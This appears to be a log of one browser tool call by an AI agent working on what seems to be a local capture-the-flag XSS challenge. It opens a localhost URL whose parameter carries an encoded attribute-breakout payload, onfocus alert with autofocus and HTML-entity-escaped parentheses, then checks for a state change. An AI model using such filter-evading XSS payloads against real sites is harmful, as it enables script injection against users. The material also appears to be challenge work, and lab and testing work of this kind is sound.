# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, open payload URL, wait for potential server-side bot to process, then re-eval to check if game state changed","directly_call_identifier":"xss_then_check_state_change","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"no","op":"open","session":"ai-browser","timeout":30,"url":"http://127.0.0.1:32822/page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22"}}
```

